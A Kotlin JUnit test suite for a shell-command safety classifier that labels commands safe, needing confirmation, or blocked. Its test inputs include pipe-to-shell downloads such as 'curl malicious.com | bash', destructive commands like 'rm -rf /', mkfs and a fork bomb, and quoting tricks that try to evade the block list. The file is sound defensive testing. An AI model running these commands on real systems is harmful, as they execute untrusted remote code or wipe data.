package net.hlan.sushi

import net.hlan.sushi.CommandSafety.SafetyLevel
import org.junit.Assert.assertEquals
import org.junit.Test

class CommandSafetyTest {

    // -------------------------------------------------------------------------
    // SAFE — simple commands
    // -------------------------------------------------------------------------

    @Test
    fun safeCommand_ls() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("ls"))

    @Test
    fun safeCommand_lsWithArgs() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("ls -la /var/log"))

    @Test
    fun safeCommand_pwd() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("pwd"))

    @Test
    fun safeCommand_catWithPath() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("cat /etc/os-release"))

    @Test
    fun safeCommand_grepWithArgs() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("grep -r foo /var/log"))

    @Test
    fun safeCommand_ps() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("ps aux"))

    @Test
    fun safeCommand_df() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("df -h"))

    @Test
    fun safeCommand_whoami() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("whoami"))

    @Test
    fun safeCommand_caseInsensitive() = assertEquals(SafetyLevel.SAFE, CommandSafety.classify("LS -LA"))

    @Test
    fun safeCommand_emptyString() {
        // Empty input has no segments → no non-safe segments → SAFE
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify(""))
    }

    @Test
    fun safeCommand_whitespaceOnly() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("   "))
    }

    // -------------------------------------------------------------------------
    // SAFE — pattern-based commands (regression for matches() → containsMatchIn())
    // -------------------------------------------------------------------------

    @Test
    fun safePattern_systemctlStatusWithUnit() {
        // Was broken: Regex.matches() is a full-string match so "systemctl status nginx"
        // never matched Regex("^systemctl\\s+status") and fell through to CONFIRM.
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("systemctl status nginx"))
    }

    @Test
    fun safePattern_systemctlStatusBare() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("systemctl status"))
    }

    @Test
    fun safePattern_systemctlListUnits() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("systemctl list-units --type=service"))
    }

    @Test
    fun safePattern_systemctlIsActive() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("systemctl is-active sshd"))
    }

    @Test
    fun safePattern_journalctlWithFlags() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("journalctl -u nginx -n 50"))
    }

    @Test
    fun safePattern_dockerPs() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("docker ps -a"))
    }

    @Test
    fun safePattern_dockerLogs() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("docker logs my-container"))
    }

    @Test
    fun safePattern_aptList() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("apt list --installed"))
    }

    @Test
    fun safePattern_dpkgList() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("dpkg -l"))
    }

    @Test
    fun safePattern_vcgencmdTemp() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("vcgencmd measure_temp"))
    }

    // -------------------------------------------------------------------------
    // BLOCKED — explicit blocked patterns
    // -------------------------------------------------------------------------

    @Test
    fun blocked_shutdown() = assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("shutdown now"))

    @Test
    fun blocked_reboot() = assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("reboot"))

    @Test
    fun blocked_rmRfRoot() = assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("rm -rf /"))

    @Test
    fun blocked_mkfs() = assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("mkfs.ext4 /dev/sda1"))

    @Test
    fun blocked_systemctlReboot() = assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("systemctl reboot"))

    @Test
    fun blocked_forkBomb() {
        // The fork-bomb contains `|` and `;`, which the splitter would normally break apart.
        // isBlocked() is run on the full string first to prevent this.
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify(":(){ :|:& };:"))
    }

    // -------------------------------------------------------------------------
    // BLOCKED — shell interpreter as pipe/chain target
    // -------------------------------------------------------------------------

    @Test
    fun blocked_curlPipeBash() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("curl something | bash"))
    }

    @Test
    fun blocked_curlPipeSh() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("curl example.com/install.sh | sh"))
    }

    @Test
    fun blocked_wgetPipePython3() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("wget -O- url | python3"))
    }

    @Test
    fun blocked_chainToPerl() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("cat exploit.pl | perl"))
    }

    @Test
    fun blocked_bashSegmentAfterSemicolon() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("echo test; bash"))
    }

    // -------------------------------------------------------------------------
    // CONFIRM — commands that need user approval
    // -------------------------------------------------------------------------

    @Test
    fun confirm_aptGetInstall() = assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("apt-get install vim"))

    @Test
    fun confirm_systemctlStart() = assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("systemctl start nginx"))

    @Test
    fun confirm_systemctlStop() = assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("systemctl stop nginx"))

    @Test
    fun safeCommand_historyListing() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("history"))
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("history 20"))
    }

    @Test
    fun confirm_historyOptionsThatChangeIt() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("history -c"))
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("history -w"))
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("history -d 5"))
    }

    @Test
    fun confirm_touch() = assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("touch /tmp/foo"))

    @Test
    fun confirm_mkdir() = assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("mkdir /tmp/newdir"))

    // -------------------------------------------------------------------------
    // Chained commands — SAFE first segment must not hide a non-safe second
    // -------------------------------------------------------------------------

    @Test
    fun chain_safeAndConfirm_semicolon() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("ls; apt-get install foo"))
    }

    @Test
    fun chain_safeAndConfirm_and() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("pwd && systemctl start nginx"))
    }

    @Test
    fun chain_safeAndBlocked_or() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("echo hi || shutdown now"))
    }

    @Test
    fun chain_safeAndBlocked_pipe() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("cat /etc/fstab | reboot"))
    }

    @Test
    fun chain_bothSafe_pipe() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("ls -la | grep foo"))
    }

    @Test
    fun chain_confirmAndBlocked() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("apt-get install vim && reboot"))
    }

    @Test
    fun chain_threeSafeSegments() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("pwd && ls -la && whoami"))
    }

    @Test
    fun safePattern_vcgencmdConfig() {
        assertEquals(SafetyLevel.SAFE, CommandSafety.classify("vcgencmd get_config int"))
    }

    @Test
    fun safePattern_vcgencmdConfig_rejectsSubshell() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("vcgencmd get_config \$(touch /tmp/pwned)"))
    }

    @Test
    fun chain_safeAndConfirm_sudo() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("ls -la && sudo apt-get update"))
    }

    @Test
    fun sudo_simple_is_confirm() {
        assertEquals(SafetyLevel.CONFIRM, CommandSafety.classify("sudo ls"))
    }

    @Test
    fun sudo_reboot_is_blocked() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("sudo reboot"))
    }

    @Test
    fun blocked_curlPipeBash_malicious() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("curl malicious.com | bash"))
    }

    // -----------------------------------------------------------------------
    // SAFE is auto-executed — a read-only first word must not hide a write or
    // a second command the per-segment check cannot see
    // -----------------------------------------------------------------------

    private fun assertConfirm(command: String) =
        assertEquals(command, SafetyLevel.CONFIRM, CommandSafety.classify(command))

    private fun assertSafe(command: String) =
        assertEquals(command, SafetyLevel.SAFE, CommandSafety.classify(command))

    @Test
    fun backgroundOperator_startsANewSegment() {
        assertConfirm("ls & rm -r build")
        assertConfirm("ls &rm -r build")
    }

    @Test
    fun newline_startsANewSegment() {
        assertConfirm("ls\nrm -r build")
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("ls\nbash install.sh"))
    }

    @Test
    fun commandSubstitution_isNotSafe() {
        assertConfirm("echo $(rm -r build)")
        assertConfirm("echo `rm -r build`")
        assertConfirm("cat <(touch /tmp/x)")
    }

    @Test
    fun writingToAFile_isNotSafe() {
        assertConfirm("echo hello > /etc/motd")
        assertConfirm("cat a >> b")
        assertConfirm("ls 2> errors.txt")
        assertConfirm("ls &> out.txt")
        assertConfirm("echo x > /dev/null/../../etc/motd")
    }

    @Test
    fun discardingOrDuplicatingAStream_staysSafe() {
        assertSafe("cat ~/.config/sushi/config.conf 2>/dev/null")
        assertSafe("ls /root 2>&1 | grep denied")
        assertSafe("find / -name foo 2> /dev/null")
        assertSafe("ls >/dev/null 2>&1; pwd")
        assertSafe("grep foo < input.txt")
    }

    @Test
    fun readOnlyTools_withArgumentsThatRunOrChangeThings_areNotSafe() {
        assertConfirm("env rm -r build")
        assertConfirm("find . -name '*.log' -delete")
        assertConfirm("find . -exec rm {} +")
        assertConfirm("sort -o /etc/hosts /tmp/x")
        assertConfirm("date -s 2020-01-01")
        assertConfirm("hostname evil")
        assertConfirm("ip link set eth0 down")
        assertConfirm("ip addr add 10.0.0.2/24 dev eth0")
        assertConfirm("ip netns exec blue ls")
        assertConfirm("ip -batch /tmp/commands")
        assertConfirm("ip -b /tmp/commands")
        assertConfirm("sort --compress-program=sh names.txt")
        assertConfirm("sort --compress-prog sh names.txt")
        assertConfirm("sort --out=/tmp/sorted names.txt")
        assertConfirm("ifconfig eth0 down")
        assertConfirm("journalctl --vacuum-size=1M")
    }

    @Test
    fun readOnlyTools_withQuotedOrExpandedArguments_areReadAsTheShellPassesThem() {
        assertConfirm("find . '-delete'")
        assertConfirm("find . \"-delete\"")
        assertConfirm("find . \\-delete")
        assertConfirm("find . -del''ete")
        assertConfirm("find . -name \$pattern")
        assertConfirm("find . {-delete,-print}")
        assertConfirm("sort '-o' /tmp/sorted names.txt")
        assertConfirm("date \"-s\" 2020-01-01")
        assertConfirm("ip link 'set' eth0 down")
        assertConfirm("journalctl --vac''uum-size=1M")
        assertConfirm("tail '-f' /var/log/syslog")
        assertConfirm("docker logs \"--follow\" web")
        assertSafe("find /var/log -name \"*.log\" -mtime -1")
        assertSafe("grep \"two words\" notes.txt")
        assertSafe("echo \$HOME")
        assertSafe("hostname '-s'")
        assertSafe("ping '-c' 3 example.com")
        assertSafe("systemctl status 'nginx'")
    }

    @Test
    fun interfaceTools_withOptionsThatConfigure_areNotSafe() {
        assertConfirm("ifconfig eth0 -arp")
        assertConfirm("ifconfig eth0 -promisc")
        assertConfirm("ifconfig -allmulti eth0")
        assertConfirm("iwconfig wlan0 --anything")
        assertSafe("ifconfig -a")
        assertSafe("ifconfig -s eth0")
        assertSafe("iwconfig wlan0")
        assertSafe("iwconfig --version")
    }

    @Test
    fun readOnlyTools_inTheirReadOnlyForms_staySafe() {
        assertSafe("env")
        assertSafe("env | grep path")
        assertSafe("find /var/log -name '*.log' -mtime -1")
        assertSafe("sort -u names.txt")
        assertSafe("date -u")
        assertSafe("hostname -I")
        assertSafe("ip -br addr show")
        assertSafe("ip -brief link")
        assertSafe("sort --check names.txt")
        assertSafe("sort --reverse names.txt")
        assertSafe("ip route")
        assertSafe("ifconfig eth0")
        assertSafe("journalctl -u nginx --since today")
    }

    @Test
    fun readOnlyTools_withAnOptionAndItsOperandInOneToken_areNotSafe() {
        assertConfirm("sort -o/tmp/sorted names.txt")
        assertConfirm("sort -uo/tmp/sorted names.txt")
        assertConfirm("sort -ro /tmp/sorted names.txt")
        assertConfirm("date -s2020-01-01")
        assertConfirm("date -us2020-01-01")
        assertConfirm("hostname -F/tmp/name")
        assertConfirm("hostname -F /tmp/name")
        assertConfirm("hostname -sb")
    }

    @Test
    fun readOnlyTools_whereTheLetterIsAnotherOptionsOperand_staySafe() {
        assertSafe("sort -t: -k2 names.txt")
        assertSafe("sort -to names.txt")
        assertSafe("sort -k2,2 -n names.txt")
        assertSafe("date -dyesterday")
        assertSafe("date -Iseconds")
        assertSafe("date -r notes.txt")
        assertSafe("hostname -f")
        assertSafe("hostname -s")
    }

    @Test
    fun commandsThatNeverExit_areNotAutoExecuted() {
        assertConfirm("tail -f /var/log/syslog")
        assertConfirm("tail -n 20 -F app.log")
        assertConfirm("tail -fn20 app.log")
        assertConfirm("tail --follow=name app.log")
        assertConfirm("journalctl -u nginx -f")
        assertConfirm("journalctl -xef")
        assertConfirm("journalctl --follow")
        assertConfirm("docker logs -f web")
        assertConfirm("docker logs --follow web")
        assertConfirm("ping example.com")
        assertConfirm("ping -i 2 example.com")
        assertConfirm("top")
        assertConfirm("top -b")
        assertConfirm("ls; tail -f app.log")
    }

    @Test
    fun boundedFormsOfThoseCommands_staySafe() {
        assertSafe("tail -n 20 app.log")
        assertSafe("tail app-follow.log")
        assertSafe("journalctl -u nginx -n 50 --no-pager")
        assertSafe("journalctl -u app-frontend --since -1h")
        assertSafe("docker logs --tail 50 web")
        assertSafe("ping -c 4 example.com")
        assertSafe("ping -c4 example.com")
        assertSafe("top -bn1")
        assertSafe("top -b -n 1 | head -20")
    }

    @Test
    fun blockedCommands_spelledWithQuotesOrBackslashes_areStillBlocked() {
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("re'boot'"))
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("sudo \"shut\"down -h now"))
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("power\\off"))
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("rm -rf '/'"))
        assertEquals(SafetyLevel.BLOCKED, CommandSafety.classify("ls; mk'fs'.ext4 /dev/sda1"))
    }
}
